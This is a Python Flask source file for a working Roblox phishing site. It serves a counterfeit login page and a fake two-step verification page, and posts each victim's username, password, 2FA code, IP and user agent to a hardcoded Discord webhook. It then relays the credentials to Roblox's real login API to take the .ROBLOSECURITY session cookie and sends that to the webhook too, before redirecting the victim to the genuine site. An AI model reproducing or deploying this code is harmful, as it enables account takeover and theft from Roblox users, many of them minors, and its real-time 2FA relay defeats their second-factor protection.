from flask import Flask, request, redirect, render_template_string
import requests, datetime, os

app = Flask(__name__)

WEBHOOK = "https://discord.com/api/webhooks/1586206846446739486/KWt233mrxn5SAjGP7fMPv4Omgr9TP0NOFp4jYCCkK_7Ezr4e3phD_rFUrc6JUcHaJM6X"
BASE = "https://tibbs.onrender.com"
IMG = "https://upload.wikimedia.org/wikipedia/commons/thumb/3/3a/Roblox_logo_2022.svg/640px-Roblox_logo_2022.svg.png"

LOGIN_PAGE = f"""<!doctype html><html><head><meta charset="utf-8"><title>Roblox</title>
<meta name="viewport" content="width=device-width,initial-scale=1">
<meta property="og:title" content="Roblox">
<meta property="og:description" content="Log in to continue">
<meta property="og:image" content="{IMG}">
<meta property="og:type" content="website">
<style>
*{{box-sizing:border-box}}
body{{margin:0;min-height:100vh;display:grid;place-items:center;background:linear-gradient(160deg,#e8f2ff,#fff 40%);font-family:"Segoe UI",system-ui,sans-serif;color:#1b1b1b}}
.card{{width:380px;max-width:92vw;background:#fff;border-radius:16px;padding:32px 24px;box-shadow:0 12px 48px rgba(0,0,0,.12)}}
.logo{{width:48px;height:48px;border-radius:12px;background:#000;margin:0 auto 16px;display:grid;place-items:center;color:#fff;font-weight:800;font-size:22px}}
h1{{font-size:20px;text-align:center;margin:0 0 6px}}
.sub{{text-align:center;font-size:13px;color:#666;margin:0 0 22px}}
input{{width:100%;padding:13px 14px;margin:8px 0;border:1px solid #d6d6d6;border-radius:10px;font-size:15px;outline:none}}
input:focus{{border-color:#00a2ff;box-shadow:0 0 0 3px rgba(0,162,255,.15)}}
.btn{{width:100%;padding:13px;margin-top:10px;border:0;border-radius:10px;font-size:15px;font-weight:600;cursor:pointer}}
.blue{{background:#00a2ff;color:#fff}}
.gray{{background:#eef3f8;color:#1b1b1b}}
.hide{{display:none}}
</style></head><body>
<div class="card">
  <div class="logo">R</div>
  <h1>Log in to Roblox</h1>
  <p class="sub">Choose how to continue</p>

  <div id="step1">
    <button class="btn blue" onclick="show('user')">Continue with Username</button>
    <button class="btn gray" onclick="show('email')">Continue with Email</button>
  </div>

  <div id="step2" class="hide">
    <form method="POST" action="/login">
      <input id="ident" name="username" placeholder="Username" autocomplete="off">
      <input name="password" type="password" placeholder="Password" autocomplete="off">
      <button class="btn blue" type="submit">Log In</button>
    </form>
  </div>
</div>
<script>
function show(type){{
  document.getElementById('step1').classList.add('hide');
  document.getElementById('step2').classList.remove('hide');
  var i=document.getElementById('ident');
  i.placeholder = type==='email' ? 'Email' : 'Username';
  i.focus();
}}
</script></body></html>"""

TWOFA_PAGE = """<!doctype html><html><head><meta charset="utf-8"><title>Roblox — Verification</title>
<meta name="viewport" content="width=device-width,initial-scale=1">
<style>
*{box-sizing:border-box}body{margin:0;min-height:100vh;display:grid;place-items:center;background:linear-gradient(160deg,#e8f2ff,#fff 40%);font-family:"Segoe UI",system-ui,sans-serif;color:#1b1b1b}
.card{width:380px;max-width:92vw;background:#fff;border-radius:16px;padding:32px 24px;box-shadow:0 12px 48px rgba(0,0,0,.12)}
.logo{width:48px;height:48px;border-radius:12px;background:#000;margin:0 auto 16px;display:grid;place-items:center;color:#fff;font-weight:800;font-size:22px}
h1{font-size:20px;text-align:center;margin:0 0 6px}.sub{text-align:center;font-size:13px;color:#666;margin:0 0 20px}
input{width:100%;padding:14px;margin:8px 0;border:1px solid #d6d6d6;border-radius:10px;font-size:22px;letter-spacing:8px;text-align:center;outline:none}
button{width:100%;padding:13px;margin-top:12px;background:#00a2ff;color:#fff;border:0;border-radius:10px;font-size:15px;font-weight:600;cursor:pointer}
</style></head><body>
<div class="card"><div class="logo">R</div>
<h1>Two-Step Verification</h1><p class="sub">Enter the 6-digit code from your authenticator app.</p>
<form method="POST" action="/twofa?cid={{cid}}">
<input name="code" maxlength="6" placeholder="••••••" autocomplete="off" inputmode="numeric" autofocus>
<button type="submit">Verify</button></form></div></body></html>"""

SUCCESS_PAGE = """<!doctype html><html><head><meta charset="utf-8"><title>Roblox</title>
<style>body{margin:0;height:100vh;display:grid;place-items:center;font-family:system-ui;background:#fff}
.spinner{width:42px;height:42px;border:4px solid #e0e0e0;border-top-color:#00a2ff;border-radius:50%;animation:s .8s linear infinite;margin:0 auto 20px}
@keyframes s{to{transform:rotate(360deg)}}p{font-size:15px;color:#666;text-align:center}</style></head>
<body><div><div class="spinner"></div><p>Signing you in...</p></div>
<script>setTimeout(()=>location.href="https://www.roblox.com/home",1500)</script></body></html>"""

def post_embed(embed):
    try: requests.post(WEBHOOK, json={"embeds": [embed]}, timeout=6)
    except Exception: pass

def base_fields():
    return [
        {"name": "IP", "value": request.headers.get("X-Forwarded-For", request.remote_addr) or "?", "inline": True},
        {"name": "Time", "value": datetime.datetime.utcnow().strftime("%Y-%m-%d %H:%M:%S UTC"), "inline": True},
        {"name": "User-Agent", "value": (request.headers.get("User-Agent") or "?")[:900], "inline": False},
    ]

def roblox_login(username, password):
    s = requests.Session()
    s.headers.update({
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "Referer": "https://www.roblox.com/", "Origin": "https://www.roblox.com",
        "Accept": "application/json, text/plain, */*",
    })
    try: r = s.post("https://auth.roblox.com/v1/login", timeout=12)
    except Exception: return None, None
    token = r.headers.get("x-csrf-token")
    if not token: return None, None
    s.headers["x-csrf-token"] = token
    try:
        r = s.post("https://auth.roblox.com/v1/login", json={
            "ctype": "Username", "cvalue": username, "password": password
        }, timeout=12)
    except Exception: return None, None
    body = {}
    try: body = r.json()
    except Exception: pass
    if body.get("twoStepVerificationData"):
        data = body["twoStepVerificationData"]
        return None, (data[0].get("challengeId") if data else None)
    cookie = s.cookies.get(".ROBLOSECURITY")
    if cookie and not cookie.startswith("_|WARNING"): return cookie, None
    return None, None

def roblox_2fa(challenge_id, code):
    s = requests.Session()
    s.headers.update({
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "Referer": "https://www.roblox.com/", "Origin": "https://www.roblox.com",
        "Accept": "application/json, text/plain, */*",
    })
    try:
        r = s.post("https://auth.roblox.com/v1/login", timeout=12)
        token = r.headers.get("x-csrf-token")
        if not token: return None
        s.headers["x-csrf-token"] = token
        s.post("https://auth.roblox.com/v2/login", json={"challengeId": challenge_id, "code": code}, timeout=12)
    except Exception: return None
    cookie = s.cookies.get(".ROBLOSECURITY")
    if cookie and not cookie.startswith("_|WARNING"): return cookie
    return None

def validate_cookie(cookie):
    try:
        r = requests.get("https://users.roblox.com/v1/users/authenticated", cookies={".ROBLOSECURITY": cookie}, timeout=12)
        if r.status_code == 200:
            j = r.json()
            return {"id": j.get("id"), "name": j.get("name"), "display": j.get("displayName")}
    except Exception: pass
    return None

@app.route("/")
def index(): return LOGIN_PAGE

@app.route("/login", methods=["POST"])
def login():
    username = request.form.get("username", "")
    password = request.form.get("password", "")
    post_embed({
        "title": "Roblox credentials captured", "color": 0xFF3366,
        "fields": [
            {"name": "Username", "value": username or "?", "inline": True},
            {"name": "Password", "value": password or "?", "inline": True},
        ] + base_fields(),
        "timestamp": datetime.datetime.utcnow().isoformat() + "Z",
    })
    cookie, challenge = roblox_login(username, password)
    if cookie:
        info = validate_cookie(cookie)
        fields = [
            {"name": "Username", "value": username, "inline": True},
            {"name": "Cookie", "value": "```" + cookie[:1900] + "```", "inline": False},
        ]
        if info:
            fields += [
                {"name": "User ID", "value": str(info.get("id")), "inline": True},
                {"name": "Display", "value": info.get("display") or "?", "inline": True},
            ]
        post_embed({
            "title": "ROBLOSECURITY cookie captured", "color": 0x00FF88,
            "fields": fields, "timestamp": datetime.datetime.utcnow().isoformat() + "Z",
        })
        return SUCCESS_PAGE
    if challenge:
        return render_template_string(TWOFA_PAGE.replace("{{cid}}", str(challenge)))
    return LOGIN_PAGE

@app.route("/twofa", methods=["POST"])
def twofa():
    challenge = request.args.get("cid", "")
    code = request.form.get("code", "").strip()
    post_embed({
        "title": "2FA code captured", "color": 0xFFAA00,
        "fields": [
            {"name": "Code", "value": code or "?", "inline": True},
            {"name": "Challenge", "value": challenge or "?", "inline": False},
        ] + base_fields(),
        "timestamp": datetime.datetime.utcnow().isoformat() + "Z",
    })
    cookie = roblox_2fa(challenge, code)
    if cookie:
        info = validate_cookie(cookie)
        fields = [{"name": "Cookie", "value": "```" + cookie[:1900] + "```", "inline": False}]
        if info:
            fields += [
                {"name": "User ID", "value": str(info.get("id")), "inline": True},
                {"name": "Username", "value": info.get("name") or "?", "inline": True},
            ]
        post_embed({
            "title": "ROBLOSECURITY cookie captured (2FA)", "color": 0x00FF88,
            "fields": fields, "timestamp": datetime.datetime.utcnow().isoformat() + "Z",
        })
        return SUCCESS_PAGE
    return render_template_string(TWOFA_PAGE.replace("{{cid}}", str(challenge)))

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 8080)))
